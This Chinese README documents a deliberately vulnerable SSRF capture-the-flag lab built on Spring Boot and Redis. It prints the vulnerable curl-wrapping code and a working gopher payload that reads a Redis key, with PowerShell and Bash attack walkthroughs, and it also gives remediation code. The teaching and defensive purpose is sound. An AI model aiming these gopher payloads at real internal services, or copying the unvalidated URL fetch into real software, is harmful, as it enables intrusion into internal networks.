# SSRF（Java · Spring Boot · Tomcat + 内网 Redis）

> CNS-A 题强化版 · 组员1 靶场场景 #4 · `ssrf-java-spring`
>
> **教学靶场声明**：本场景的应用源码**故意包含服务端请求伪造（SSRF）漏洞**，仅用于本地隔离环境中的网络安全教学与演练，禁止部署到公网、校园网公共网段或任何生产环境。

---

## 一、场景概览

| 项目 | 内容 |
|---|---|
| 场景 ID | `ssrf-java-spring` |
| 漏洞类别 | 服务端请求伪造（SSRF），OWASP **A01:2025**，CWE-918 |
| 技术栈 | Java 17 · Spring Boot 3.3.5 · 内嵌 Apache Tomcat 10.1.31 · 系统 curl 7.81 · 内网 Redis 7.4 |
| 难度 | medium |
| 应用端口 | 容器内 `8080`（compose 默认 `${HOST_PORT:-8080}:8080`） |
| 容器形态 | **两容器**：`app`（预览应用）+ `redis`（Flag 靶标，仅 compose 内网可达，不发布宿主端口） |
| 内存 / CPU 限制 | app `768m` / `1.0`，非 root（uid/gid `10001`）；redis `96m` / `0.5`（进程降权为镜像内置 redis 用户 uid 999） |
| Flag 位置 | 内网 Redis `redis:6379` 的字符串键 **`range:flag`** |
| 通关校验 | `POST /verify`，入参 `{"flag":"..."}`，返回 `{"passed":true|false}` |
| 漏洞点 | `GET /api/preview?url=...` 把用户 URL 原样交给服务端 curl，不校验主机、端口与协议（仅用 `--proto` 排除 `file`），可用 `gopher://` 访问内网 Redis |
| 修复对照 | 仅允许 `http/https` + 解析后校验/固定公网 IP（拒绝回环、私网、链路本地、元数据等）+ 限制重定向 + 服务端出网策略与 Redis 最小权限 |

业务包装为浅色、简洁的中文「素材预览 / 链接预览」工具：正常输入一个 URL，页面展示标题、正文摘要与状态（`HTTP 200` 等）。页面不显示题面、Hint、分值、Flag 提交表单，也不出现「SSRF」等实现提示；这些信息由平台承载。

![素材预览首页](docs/evidence/01-link-preview.png)

---

## 二、交付物清单

```
challenges/ssrf-java-spring/
├── docker-compose.yml              # 统一调度入口：app + redis，FLAG 注入，资源限制与健康检查
├── Dockerfile                      # 多阶段：Maven 构建 + Temurin 17 JRE 运行（安装 curl、redis-tools）
├── .dockerignore
├── .gitignore
├── meta.json                       # 场景元数据契约（id/owasp/category 保持不变，hint 与页面业务对齐）
├── flag.txt                        # 开发默认 flag（与 compose 默认值一致；生产由调度器 FLAG 覆盖）
├── docker/
│   └── entrypoint.sh               # 写入 FLAG 到 Redis → unset FLAG → exec java
├── src/                            # Maven 工程源码（没有预构建 JAR，镜像构建时从源码打包）
│   ├── pom.xml
│   └── src/main/
│       ├── java/com/cnsrange/ssrf/
│       │   ├── SsrfPreviewApplication.java
│       │   ├── controller/{PreviewController,VerifyController,HealthController}.java
│       │   └── service/{PreviewService,RedisClient,FlagStore}.java
│       └── resources/
│           ├── application.yml
│           └── static/
│               ├── index.html       # 浅色简洁的「素材预览 / 链接预览」首页
│               ├── style.css
│               ├── app.js
│               └── demo/article.html# 内置演示文档（正常功能验证使用，不依赖外网）
├── scripts/
│   └── smoke_test.py               # 端到端冒烟测试（仅 Python 标准库，带参数时 23 项断言）
├── docs/evidence/
│   ├── smoke-test-output.txt       # 最近一次完整冒烟测试真实输出（23/23）
│   └── verification-report.md      # 验证环境、构建/运行结果、攻击链、自定义 FLAG 隔离等
└── README.md                       # 本文档
```

`meta.json` 关键字段（完整内容见文件）：

```json
{
  "id": "ssrf-java-spring",
  "compose": "docker-compose.yml",
  "appService": "app",
  "appPort": 8080,
  "memoryLimit": "768m",
  "flagType": "env",
  "verifyPath": "/verify",
  "timeoutMinutes": 30
}
```

`id`、`category`、`owasp` 保持原值；`name`、`techStack`、`difficulty`、`timeoutMinutes` 等保持原有契约。`hint` 从「图片加载接口…」调整为「链接预览接口可以填写任意地址，尝试访问同一网络内的其他服务。」以匹配实际页面；Hint 只由平台展示，不出现在应用页面。

---

## 三、架构与启动流程

```
        宿主机 127.0.0.1:${HOST_PORT:-8080}
                        │  仅 app 的 8080 发布到宿主
                        ▼
┌──────────────────── compose 内部网络（cns-<project>_default）────────────────────┐
│                                                                                │
│  ┌────────────────────────── app 容器（uid 10001，mem 768m）──────────────────┐  │
│  │  Spring Boot 3.3.5 + 内嵌 Tomcat 10.1.31，监听 0.0.0.0:8080                 │  │
│  │                                                                          │  │
│  │  GET  /                     浅色中文「素材预览」首页（静态资源）             │  │
│  │  GET  /demo/article.html    内置演示文档                                   │  │
│  │  GET  /api/preview?url=...  ProcessBuilder 参数列表调用系统 curl 抓取 URL   │  │
│  │                             不校验主机/端口/协议 → SSRF 漏洞点              │  │
│  │  POST /verify               RedisClient GET range:flag → 摘要恒定时间比较    │  │
│  │  GET  /healthz              Redis PING → {"status":"UP"|"DOWN"}            │  │
│  └──────────────────────────────────┬───────────────────────────────────────┘  │
│                                     │ 仅内网 6379/tcp（无宿主端口）               │
│                                     ▼                                          │
│  ┌──────────────────── redis 容器（redis:7.4-alpine，mem 96m）────────────────┐  │
│  │  redis-server *:6379   --save "" --appendonly no --timeout 1               │  │
│  │  key range:flag = 当前实例 FLAG（仅存在于内存）                              │  │
│  └──────────────────────────────────────────────────────────────────────────┘  │
│                                                                                │
└────────────────────────────────────────────────────────────────────────────────┘

app entrypoint 启动顺序：
  1. 读取 FLAG（未注入时回退镜像内 /app/flag.txt，仅开发用）；
  2. 等待 redis PING = PONG（compose 也已通过 depends_on: condition: service_healthy 等待）；
  3. 通过 stdin 把 FLAG 写入 Redis 的 range:flag（`redis-cli -x SET`，不放进命令行参数、不打印值）；
  4. 再次读取并比对写入结果（不打印值）；
  5. `unset FLAG` 后 `exec java ... -jar /app/app.jar`，Java 进程环境中不再有 FLAG。
```

**为什么 app 进程环境中没有 FLAG？** 调度器按 `flagType=env` 把 `FLAG` 注入 app 容器，entrypoint 读取后写入 Redis，并在 `exec java` 前执行 `unset FLAG`。因此 Java 进程（PID 1）的 `/proc/1/environ` 中不存在 `FLAG`；应用只在 `/verify` 时从 Redis 读取期望值，且只返回布尔结果。`docker inspect` 仍能看到 compose 注入的 `Config.Env`，这是 Docker 传参机制本身，不代表 Java 进程持有该变量。

**构建方式**：

- 阶段 1：`maven:3.9-eclipse-temurin-17`，先 `mvn dependency:go-offline`，再拷贝源码执行 `mvn -DskipTests package`，产物为 `target/ssrf-java-spring.jar`。
- 阶段 2：`eclipse-temurin:17-jre-jammy`，`apt-get install curl redis-tools ca-certificates`，创建 uid/gid `10001` 的 `range` 用户，拷贝 JAR、entrypoint 与开发默认 `flag.txt`，`USER 10001:10001`。
- 本机无需 Maven/JDK；`docker compose up -d --build` 即可构建。首次构建需要容器访问 Maven Central 与 Ubuntu 软件源。
- 运行镜像内置 curl 7.81 已支持 `gopher` 协议；`redis-tools` 提供 entrypoint 使用的 `redis-cli`。
- JVM 参数：`-Xms32m -Xmx256m -XX:MaxMetaspaceSize=128m ... -XX:+UseSerialGC -XX:ActiveProcessorCount=1`，在 768m 限制内实测约 136MiB。

**Redis 为何加 `--timeout 1`？** 它让 Redis 在响应后约 1 秒关闭空闲连接，这样 curl 仅发送一条 `GET range:flag`（负载中不追加 `QUIT`）也能读到响应并以退出码 0 正常结束。该行为已用独立 Redis 容器实测（详见验证报告第 4 节）；追加 `QUIT` 的负载同样可用。此参数不影响正常 Redis 功能，也不改变「curl 以参数列表调用、不经过 shell」的设计。

---

## 四、快速开始

在场景目录 `challenges/ssrf-java-spring/` 下执行（Windows PowerShell；请使用 `curl.exe` 而非别名 `curl`）：

```powershell
# 推荐用独立项目名与端口，避免与本机其他场景（如占用 8080 的 sqli 场景）冲突
$env:HOST_PORT = '18004'
docker compose -p cns-ssrf up -d --build

# 查看状态与日志
docker compose -p cns-ssrf ps
docker compose -p cns-ssrf logs -f app

# 健康检查
curl.exe -sS http://127.0.0.1:18004/healthz
# {"status":"UP"}

# 浏览器访问
# http://127.0.0.1:18004

# 停止并销毁实例（含 Redis 内存数据）
docker compose -p cns-ssrf down
Remove-Item Env:HOST_PORT
```

如果不传 `HOST_PORT`、不加 `-p`，则按契约默认发布 `8080:8080`，项目名为目录名 `ssrf-java-spring`：

```powershell
docker compose up -d --build
# http://127.0.0.1:8080
```

> 本机验证时 sqli 场景已占用 8080，因此本场景实际使用 `HOST_PORT=18004`、项目名 `cns-ssrf`。首次构建需要下载 Maven 依赖与 apt 包；构建完成后正常功能不依赖外网。本场景验证时镜像约 465MB，容器约 10~15 秒进入 `healthy`。

### 4.1 注入自定义 FLAG（调度器等价操作）

```powershell
$env:FLAG = 'flag{my-unique-ssrf-flag}'
$env:HOST_PORT = '18014'
docker compose -p my-ssrf-project up -d --build
Remove-Item Env:FLAG, Env:HOST_PORT
```

```bash
# Bash
FLAG='flag{my-unique-ssrf-flag}' HOST_PORT=18014 docker compose -p my-ssrf-project up -d --build
```

每个实例必须使用不同的 `FLAG`。已实测两个实例同时运行时，实例 B 的 SSRF 读到自己的自定义 Flag 并通过自己的 `/verify`，实例 A 拒绝实例 B 的 Flag，实例 B 也拒绝开发默认 Flag（详见验证报告第 7 节）。

### 4.2 给调度器的对接要点

| 项目 | 约定 |
|---|---|
| 服务名 / 镜像 | compose service `app`（镜像 `cns-range/ssrf-java-spring:latest`）；内部靶标 service `redis`（镜像 `redis:7.4-alpine`） |
| 拉起 / 回收 | `docker compose -p <instance-project> up -d` / `docker compose -p <instance-project> down` |
| 并发实例 | compose **未设置** `container_name`，调度器使用不同 `-p` 项目名即可并发实例；实例网络互相隔离 |
| flag 注入 | 只给 app 服务注入环境变量 `FLAG=<唯一值>`（`meta.flagType=env`）；entrypoint 启动时写入 Redis `range:flag`，随后从 Java 进程环境移除 |
| 端口 | app 容器内 `8080`，`HOST_PORT` 可覆盖宿主端口（`HOST_PORT=0` 可由 Docker 随机分配）；redis 不发布宿主端口。最终以 `meta.appPort` 为准 |
| 通关校验 | 调度器把用户提交值 POST 到实例 `http://<实例>:8080/verify`，`Content-Type: application/json`，请求体 `{"flag":"用户提交值"}`，依据响应 `passed` 布尔值记录通关 |
| 健康检查 | `GET /healthz`（Redis PING 成功返回 200 `{"status":"UP"}`，否则 503 `{"status":"DOWN"}`）；compose 已内置 app 与 redis 两个 healthcheck |
| 资源限制 | app：`mem_limit: 768m`、`cpus: 1.0`、`pids_limit: 256`、`user: "10001:10001"`；redis：`mem_limit: 96m`、`cpus: 0.5`、`pids_limit: 64`；均 `no-new-privileges` |
| 网络隔离 | redis 仅加入 compose 默认网络，不发布端口；app 只发布 `8080`。调度器为每个实例使用独立 compose 项目网络，实例间不互通 |
| 数据生命周期 | Redis 不持久化（`--save "" --appendonly no`）；`down` 后数据随容器删除，`up` 时重新注入当前 `FLAG` |

> 即使未传 `FLAG`，compose 也会给开发默认值 `flag{dev_ssrf_java_spring_2026}`（与 `flag.txt` 一致）；生产调度必须显式注入唯一值，不能依赖默认值。

---

## 五、接口契约

| 方法 | 路径 | 说明 |
|---|---|---|
| GET | `/` | 浅色简洁「素材预览」首页（静态 `index.html`），只有链接输入与预览结果，无题面/Hint/Flag 表单 |
| GET | `/demo/article.html` | 内置演示文档「春季新品素材包 · 使用说明」，用于正常预览功能验证 |
| GET | `/api/preview?url=<URL>` | **链接预览接口（存在 SSRF）**。服务端用 curl 抓取 `url` 并返回 JSON。`url` 缺失或空白 → `400 {"success":false,...,"error":"请输入要预览的链接"}`；超过 4096 字符 → `400`。不校验主机/端口/协议，仅通过 curl `--proto` 排除 `file` |
| GET | `/healthz` | 健康检查：Redis PING 成功 → `200 {"status":"UP"}`；否则 `503 {"status":"DOWN"}`。不泄露 Flag、Redis 地址或内部路径 |
| POST | `/verify` | **通关校验**：请求 `{"flag":"..."}` → `200 {"passed":true|false}`。期望值从 Redis `range:flag` 读取，对输入与期望值取 SHA-256 后使用 `MessageDigest.isEqual` 恒定时间比较；缺失/非字符串/空值返回 `passed:false`；Redis 不可用返回 `503 {"passed":false,"error":"校验服务暂不可用，请稍后重试"}`；不回显期望 Flag |

`/api/preview` 成功响应字段：

| 字段 | 含义 |
|---|---|
| `success` | curl 是否以退出码 0 完成（HTTP 404 等仍为 `true`，通过 `httpStatus` 体现） |
| `url` | 请求中提交的原始 URL |
| `status` | `HTTP <code>` 或非 HTTP 响应的「已获取」；失败为「获取失败」 |
| `httpStatus` | HTTP 状态码；gopher/ftp 等非 HTTP 响应为 `0` |
| `title` | HTML 提取的 `<title>`；非 HTML 响应取目标主机（如 `redis:6379`、`127.0.0.1:8080`）；失败为「链接预览」 |
| `content` | HTML 去除脚本/样式/标签后的可见文本；非 HTML（如 Redis RESP）为原始响应文本；最长 6000 字符 |
| `contentType` | curl 返回的内容类型（gopher 为空） |
| `effectiveUrl` | curl 最终生效 URL（跟随最多 3 次重定向） |
| `bytes` | 响应体字节数 |
| `elapsedMs` | 服务端抓取耗时（毫秒） |
| `error` | 仅失败时出现，给出可读原因（含 curl 错误信息） |

正常预览示例（演示文档，实际响应节选）：

```json
{
  "success": true,
  "url": "http://127.0.0.1:8080/demo/article.html",
  "status": "HTTP 200",
  "httpStatus": 200,
  "title": "春季新品素材包 · 使用说明",
  "content": "素材中心 示例文档 春季新品素材包 · 使用说明 本文用于演示链接预览工具的正常效果 ...",
  "contentType": "text/html",
  "effectiveUrl": "http://127.0.0.1:8080/demo/article.html",
  "bytes": 4594,
  "elapsedMs": 52
}
```

`/verify` 示例：

```powershell
$base = 'http://127.0.0.1:18004'
$body = @{ flag = 'flag{dev_ssrf_java_spring_2026}' } | ConvertTo-Json -Compress
(Invoke-WebRequest -Method Post -Uri "$base/verify" -ContentType 'application/json' -Body $body -UseBasicParsing).Content
# {"passed":true}
```

```bash
curl -s -X POST http://127.0.0.1:18004/verify -H 'Content-Type: application/json' \
  -d '{"flag":"flag{dev_ssrf_java_spring_2026}"}'
# {"passed":true}
```

> PowerShell 中不要用 `curl.exe -d '{"flag":"..."}'` 直接拼 JSON：Windows PowerShell 5.1 可能吞掉内部双引号导致 400；请用 `Invoke-WebRequest`/`Invoke-RestMethod` 的 `-Body`，或改用 Python/curl 的正确转义。服务端对带首尾空白的提交值会 trim 后再比较。

---

## 六、漏洞说明

### 6.1 漏洞点：预览接口没有限制目标地址（SSRF）

位置：`src/src/main/java/com/cnsrange/ssrf/service/PreviewService.java` 的 `preview()`。

```java
// 教学代码：使用参数列表调用 curl，不经过 shell（因此不是命令注入）；
// 但 url 直接作为最后一个参数传入，没有主机、端口、协议校验（仅用 --proto 排除了 file）。
List<String> command = List.of(
        "curl", "-sS", "--globoff",
        "--max-time", "8", "--connect-timeout", "4",
        "--max-filesize", "262144", "--max-redirs", "3", "-L",
        "--proto", "=http,https,gopher,gophers,ftp,ftps,dict,telnet",
        "-w", "\n" + META_MARKER + "%{http_code}|%{content_type}|%{url_effective}",
        "--",
        url);
ProcessBuilder builder = new ProcessBuilder(command);
```

- `ProcessBuilder(List<String>)` 不经过 shell，`--` 防止 URL 以 `-` 开头被当成 curl 参数，因此不存在命令注入与参数注入；但 curl 仍会按 URL 发起网络请求。
- `--proto` 只排除了 `file`，保留了 `http/https/gopher/gophers/ftp/ftps/dict/telnet`。没有对解析后的 IP、端口、重定向目标做任何检查。
- 当前容器网络内除 `app` 外还有 `redis:6379`。用户可让服务端访问 `http://redis:6379/`，但 Redis 不识别 HTTP，返回空响应；改用 curl 支持的 gopher 协议即可逐字节控制发送给 Redis 的请求。
- 应用返回抓取结果中的 `content`，因此内网服务的响应会随预览结果回显给用户。

### 6.2 Flag 的存放与 gopher 读取

Flag 由调度器通过 app 服务的环境变量 `FLAG` 注入。`docker/entrypoint.sh` 在启动 Java 前：

```sh
printf '%s' "$FLAG" | redis-cli -h "$REDIS_HOST" -p "$REDIS_PORT" -x SET "$FLAG_KEY" >/dev/null 2>&1
unset FLAG
exec java ${JAVA_OPTS:-} -jar "$APP_DIR/app.jar"
```

- Redis 键名：**`range:flag`**（类型 string，无过期时间）。值只在 Redis 内存中，镜像层与普通文件中没有运行时 Flag。
- Java 进程环境中没有 `FLAG`；`/healthz`、首页、静态资源、演示页、`/verify` 响应都不返回它。
- `/verify` 从 Redis 读取期望值后只返回 `passed` 布尔值；没有可以直接读取 Flag 的正常 HTTP 接口。

Redis 不支持 HTTP，但 gopher 允许客户端把任意字节作为连接数据发送。curl 对 `gopher://host:port/_<data>` 的处理是：以 `_` 开头的选择器内容按百分号解码后**原样发送**。因此：

```text
gopher://redis:6379/_GET%20range%3Aflag%0D%0A
                 │   │     │     │     └─ %0D%0A = CRLF，结束命令
                 │   │     │     └─────── %3A = ':'，键名 range:flag 的 URL 编码
                 │   │     └───────────── %20 = 空格
                 │   └─────────────────── 选择器数据开始标记
                 └─────────────────────── gopher 协议，目标内网服务名 redis、端口 6379
```

实际发送给 Redis 的字节是：

```text
GET range:flag\r\n
```

Redis 返回 RESP 批量字符串：

```text
$31\r\n
flag{dev_ssrf_java_spring_2026}\r\n
```

（`$31` 表示后续批量字符串长度为 31 字节。）应用的预览响应 `content` 字段即为 `$31\nflag{...}\n`，Flag 随预览结果返回。Redis 配置 `--timeout 1` 会让空闲连接在响应后约 1 秒被服务端关闭，使 curl 在不需要追加 `QUIT` 的情况下正常退出。

> 在独立 Redis 探测环境（redis:7.4-alpine，`--timeout 1`）中，以下三个负载均已实测返回 `$18\r\nflag{probe_abc123}\r\n`：`gopher://redis:6379/_GET%20range:flag%0D%0A`（键中冒号未编码）、`gopher://redis:6379/_GET%20range%3Aflag%0D%0A`（冒号编码，本场景正式使用）、以及追加 `%0D%0AQUIT%0D%0A` 的版本。正式测试使用第一个编码形式的键（`%3A`）。

---

## 七、攻击步骤（已实测）

### 7.1 浏览器手动通关

1. 打开 `http://127.0.0.1:18004`（默认宿主端口为 8080），看到浅色简洁的「素材预览」页面。
2. 输入框默认填入 `http://127.0.0.1:8080/demo/article.html`，点击「生成预览」，结果卡片显示标题 **春季新品素材包 · 使用说明**、状态 **HTTP 200** 与正文摘要，证明正常功能可用。
3. 在「链接地址」输入框填入下面的地址并点击「生成预览」：

   ```text
   gopher://redis:6379/_GET%20range%3Aflag%0D%0A
   ```

4. 结果卡片显示标题 **redis:6379**、状态 **已获取**、正文内容：

   ```text
   $31
   flag{dev_ssrf_java_spring_2026}
   ```

   页面不会出现「SSRF」「Flag」提示或提交表单；Flag 由平台提交（平台调用实例 `/verify`），本地可直接调用 `/verify` 验证。
5. 把读出的 Flag 提交到平台，或本地执行下方 `/verify` 请求，返回 `{"passed":true}`。

> 界面截图见 [`docs/evidence/01-link-preview.png`](docs/evidence/01-link-preview.png)。

### 7.2 命令行 / 脚本复现（Windows PowerShell）

```powershell
$base = 'http://127.0.0.1:18004'

# 1) 正常预览演示文档
$demo = [uri]::EscapeDataString('http://127.0.0.1:8080/demo/article.html')
(Invoke-RestMethod "$base/api/preview?url=$demo").title
# 春季新品素材包 · 使用说明

# 2) 确认普通 HTTP 访问 Redis 拿不到内容
$plain = [uri]::EscapeDataString('http://redis:6379/')
$plainResult = Invoke-RestMethod "$base/api/preview?url=$plain"
$plainResult.success   # False
$plainResult.error     # 无法获取该链接的内容：curl: (52) Empty reply from server

# 3) 核心 SSRF：gopher 读取内网 Redis 的 range:flag
$payload = 'gopher://redis:6379/_GET%20range%3Aflag%0D%0A'
$preview = Invoke-RestMethod ("$base/api/preview?url=" + [uri]::EscapeDataString($payload))
$preview.status        # 已获取
$preview.title         # redis:6379
$preview.content       # $31\r\nflag{dev_ssrf_java_spring_2026}\r\n（显示为多行）

# 4) 从预览结果提取 Flag 并提交 /verify
$flag = [regex]::Match($preview.content, 'flag\{[^}]+\}').Value
$body = @{ flag = $flag } | ConvertTo-Json -Compress
Invoke-RestMethod -Method Post -Uri "$base/verify" -ContentType 'application/json' -Body $body
# passed
# ------
#    True

# 5) 反例：错误 Flag
$wrong = @{ flag = 'flag{wrong}' } | ConvertTo-Json -Compress
(Invoke-WebRequest -Method Post -Uri "$base/verify" -ContentType 'application/json' -Body $wrong -UseBasicParsing).Content
# {"passed":false}
```

Bash（Git Bash）等价关键命令：

```bash
BASE='http://127.0.0.1:18004'
PAYLOAD='gopher://redis:6379/_GET%20range%3Aflag%0D%0A'
curl -sG "$BASE/api/preview" --data-urlencode "url=$PAYLOAD"
# ... "status":"已获取","title":"redis:6379","content":"$31\nflag{dev_ssrf_java_spring_2026}\n" ...
curl -s -X POST "$BASE/verify" -H 'Content-Type: application/json' \
  -d '{"flag":"flag{dev_ssrf_java_spring_2026}"}'
# {"passed":true}
```

> 说明：`Invoke-RestMethod`/`curl -G --data-urlencode` 会把负载中 `%` 再次编码为 `%25` 作为查询参数传输，由后端 `@RequestParam` 解码还原为上面的 gopher URL；不要手工重复编码。也可以把键中的冒号直接写作 `range:flag`（`gopher://redis:6379/_GET%20range:flag%0D%0A`），已实测同样可读；正式负载与冒烟脚本使用 `%3A`。

### 7.3 一键冒烟测试

```powershell
python scripts\smoke_test.py --base-url http://127.0.0.1:18004 --expected-flag "flag{dev_ssrf_java_spring_2026}"
```

脚本仅使用 Python 标准库，按健康检查、页面收敛（无题面/Hint/Flag 表单/实现提示）、正常预览（演示文档/首页/`/healthz`）、错误输入、`file://` 拒绝、普通 HTTP 访问 Redis 无 Flag、gopher SSRF 返回 Redis 响应并提取 Flag、`/verify` 正反例（错误/缺失/空/非字符串/正确）、`GET /verify` 经预览不泄露、以及各公共面不含提取到的 Flag 共 **23 项**逐项输出 `[PASS]`，全部通过时退出码为 0。不传 `--expected-flag` 时执行 21 项断言。

本机实测输出见 [`docs/evidence/smoke-test-output.txt`](docs/evidence/smoke-test-output.txt)：**23/23 通过，0 失败**。

---

## 八、修复对照

| 漏洞根因 | 修复措施 | 本场景修复示例 |
|---|---|---|
| 未校验 URL 协议 | 协议白名单，只允许 `http/https` | 入口先校验 `URI.getScheme()`，curl 参数改为 `--proto =http,https`、`--proto-redir =http,https`，移除 gopher/dict/ftp 等 |
| 未校验目标主机/端口 | 解析 DNS 后校验所有 IP，拒绝内网与本机地址；只允许 80/443 | 拒绝回环、私网、链路本地（含 `169.254.169.254`）、多播、CGNAT、IPv6 ULA 等；禁止 URL 携带 userinfo |
| 先检查域名再让 curl 自行解析，存在 DNS rebinding/TOCTOU | 连接到已校验的 IP，或在连接层固定解析结果 | 改用进程内 HTTP 客户端并定制 DNS 解析；或校验后用 curl `--resolve` 固定 IP 并保留 Host/SNI；每次重定向后重新校验 |
| 跟随重定向绕过检查 | 禁止重定向，或对每个跳转重新执行同一校验 | 使用 `--proto-redir =http,https` 且不盲目 `-L`；进程内客户端对每跳调用 `validateTarget` |
| 服务端可访问内网 Redis，且 Redis 无认证 | 网络分区 + Redis 最小权限 | app 与 Redis 分属不同网络/安全组，仅允许必要的应用访问；Redis 开启 `requirepass` 或 ACL（本场景为故意保留的连通性） |
| 把敏感 Flag 放在可被 SSRF 读到的无认证缓存 | 不将高价值秘密放在可被业务网络到达的服务中；校验服务隔离 | `/verify` 可从独立秘密存储读取期望值或只保存哈希；至少对 Redis 做认证与网络隔离 |
| 预览响应原样回显任意内网响应 | 限制响应类型、大小与内容，错误信息收敛 | 仅接受 `text/html` 等白名单类型；限制大小/超时；对最终用户只展示必要摘要 |

### 8.1 URL 与目标地址校验示例

```java
private static final Set<String> ALLOWED_SCHEMES = Set.of("http", "https");

void validateTarget(URI uri) throws UnknownHostException {
    String scheme = uri.getScheme();
    if (scheme == null || !ALLOWED_SCHEMES.contains(scheme.toLowerCase(Locale.ROOT))) {
        throw new IllegalArgumentException("仅允许 http/https");
    }
    if (uri.getUserInfo() != null) {
        throw new IllegalArgumentException("URL 不允许携带用户信息");
    }
    String host = uri.getHost();
    if (host == null || host.isBlank()) {
        throw new IllegalArgumentException("缺少主机名");
    }
    int port = uri.getPort();
    if (port != -1 && port != 80 && port != 443) {
        throw new IllegalArgumentException("仅允许 80/443 端口");
    }
    // 必须检查所有解析结果；随后应连接到这些已校验的地址，而不是让底层库重新解析
    for (InetAddress address : InetAddress.getAllByName(host)) {
        if (isBlocked(address)) {
            throw new IllegalArgumentException("目标地址不允许访问");
        }
    }
}

private boolean isBlocked(InetAddress address) {
    if (address.isAnyLocalAddress() || address.isLoopbackAddress()
            || address.isLinkLocalAddress() || address.isSiteLocalAddress()
            || address.isMulticastAddress()) {
        return true;
    }
    byte[] bytes = address.getAddress();
    if (bytes.length == 4) {
        int first = bytes[0] & 0xFF;
        int second = bytes[1] & 0xFF;
        if (first == 0) return true;                                 // 0.0.0.0/8
        if (first == 100 && second >= 64 && second <= 127) return true; // 100.64.0.0/10 (CGNAT)
        if (first == 169 && second == 254) return true;              // 链路本地 / 云元数据
        if (first == 192 && second == 0 && (bytes[2] & 0xFF) == 0) return true; // 192.0.0.0/24 等保留段按需补充
    } else if (bytes.length == 16) {
        int first = bytes[0] & 0xFF;
        if ((first & 0xFE) == 0xFC) return true;                     // IPv6 ULA fc00::/7
    }
    return false;
}
```

实际修复时建议直接使用进程内 HTTP 客户端并支持自定义 DNS 解析/连接 IP 固定（如 Apache HttpClient 的自定义 `DnsResolver` 或 OkHttp 的 `EventListener`/拦截器方案），不要在校验后再交给会重新解析域名的外部进程。若仍用 curl，须用 `--proto =http,https --proto-redir =http,https`，并通过 `--resolve host:port:validated_ip` 固定目标，限制 `--max-redirs` 或在每跳后重新校验。

### 8.2 回归验证建议

- 修复后，`gopher://redis:6379/_GET%20range%3Aflag%0D%0A`、`gopher://...`、`dict://...`、`file://...` 均应被拒绝（400 或 `success:false`），响应中不出现 Flag。
- `http://127.0.0.1:8080/healthz`、`http://redis:6379/`、`http://169.254.169.254/latest/meta-data/` 等内网目标应被 IP 校验拦截；重定向到内网的 URL 也应被拦截。
- 正常公网 `http/https` 预览（或本场景内置的演示文档）仍应返回标题、正文与状态。
- 现有漏洞版冒烟脚本针对漏洞版断言，修复后需改为断言上述攻击被拦截；本交付保留漏洞版供教学使用，修复代码仅作文档对照，不改变靶场行为。

---

## 九、验证记录

测试环境：Windows 11 宿主机 · Docker 29.10.2 / Docker Compose v5.8.1 · Python 3.14.7 · 项目名 `cns-ssrf` · 宿主端口 `18004`。完整记录与证据见 [`docs/evidence/verification-report.md`](docs/evidence/verification-report.md)。

| 验证项 | 结果 |
|---|---|
| 多阶段镜像构建（`docker compose -p cns-ssrf build`） | ✅ 成功，镜像 `cns-range/ssrf-java-spring:latest` 465MB，ID `f781d5702232` |
| 两个容器启动与健康检查 | ✅ `cns-ssrf-app-1`、`cns-ssrf-redis-1` 均 `healthy`；`/healthz` → `200 {"status":"UP"}` |
| 非 root | ✅ app 进程 Java PID 1 为 uid/gid `10001(range)`；redis-server 进程为 uid 999 |
| Java 进程环境移除 FLAG | ✅ `/proc/1/environ` 仅 14 个键，无 `FLAG`；app 日志无 `flag{...}` 匹配（0 次） |
| Redis 不发布宿主端口 | ✅ `docker port cns-ssrf-redis-1` 无输出；仅 app 发布 `18004->8080` |
| Redis key `range:flag` | ✅ 类型 `string`、TTL `-1`、值与当前注入 FLAG 一致；`CONFIG GET timeout` → `1` |
| 正常预览演示文档 | ✅ `success=true`，标题「春季新品素材包 · 使用说明」，`HTTP 200`，正文含「素材概览」 |
| 正常预览应用首页 / `/healthz` | ✅ 均成功，`/healthz` 内容 `{"status":"UP"}` 且不含 Flag |
| 空 url / 缺失 url 参数 | ✅ 均 400 且 `success=false` |
| `file:///etc/passwd` | ✅ `success=false`，curl 拒绝 file 协议，未读到本地文件 |
| 普通 HTTP 预览 `http://redis:6379/` | ✅ `success=false`（curl 52 Empty reply），响应无 Flag；Redis 记录跨协议告警 |
| gopher SSRF 读取 Redis | ✅ `success=true`，`status="已获取"`，`title="redis:6379"`，`content="$31\nflag{dev_ssrf_java_spring_2026}\n"`，耗时约 1.3~1.7 秒（冒烟存档为 1634ms） |
| SSRF 提取 Flag 提交 `/verify` | ✅ `200 {"passed":true}`，响应不含 Flag |
| `/verify` 错误 / 缺失 / 空值 / 非字符串 | ✅ 均 `200 {"passed":false}` |
| 公共面不直接泄露 Flag | ✅ 首页、`/healthz`、`/app.js`、`/style.css`、演示页、错误 `/verify` 响应均不含提取到的 Flag；经预览访问 `GET /verify`（上游 405）也不泄露 |
| 自定义 FLAG 实例 B（端口 18014） | ✅ 实例 B 冒烟 **23/23**，SSRF 读到自定义值；A 拒绝 B 的 Flag、B 拒绝开发默认 Flag、B 接受自己的 Flag；测试后已 `down` |
| 重启 app | ✅ 约 7.3 秒恢复 healthy，entrypoint 重新写入 Flag；重启后完整冒烟再次 **23/23** |
| 内存占用（768m 限制下） | ✅ app 约 136.2MiB（pids 25）；redis 约 12.25MiB（pids 6），无 OOM/重启 |
| 自动化冒烟测试 `scripts/smoke_test.py` | ✅ **23/23 通过**（带 `--expected-flag`），输出存档 [`docs/evidence/smoke-test-output.txt`](docs/evidence/smoke-test-output.txt) |
| 页面截图 | ✅ [`docs/evidence/01-link-preview.png`](docs/evidence/01-link-preview.png)（Edge 无头浏览器实际渲染） |

---

## 十、边界说明与注意事项

1. **仅教学使用**：SSRF 漏洞是刻意保留的。不要把本实例暴露到公网或不可信网络；建议只在调度器分配的隔离网络中运行。场景内的 Redis 无认证且与 app 同网，这是为教学链路刻意设计的。
2. **仅注入 app，不注入 redis**：`flagType=env` 的 `FLAG` 只出现在 app 服务环境变量中；entrypoint 写入 Redis 后在 Java 启动前 `unset FLAG`。请勿在调度器中给 redis 额外注入 `FLAG`，也不要修改 compose 让 Redis 发布宿主端口。
3. **Flag 生命周期**：镜像内 `flag.txt` 只是开发默认值，运行时由 `FLAG` 覆盖并写入 Redis。Redis 关闭持久化，`docker compose down` 后数据随容器删除，`up` 时重新注入。只重启 `redis` 而 app 不重启会导致 Flag 丢失（`/healthz` 变 DOWN、`/verify` 503），需要重启 app 或整个项目让 entrypoint 重新写入。调度器以项目级 `up/down` 管理时不受影响。
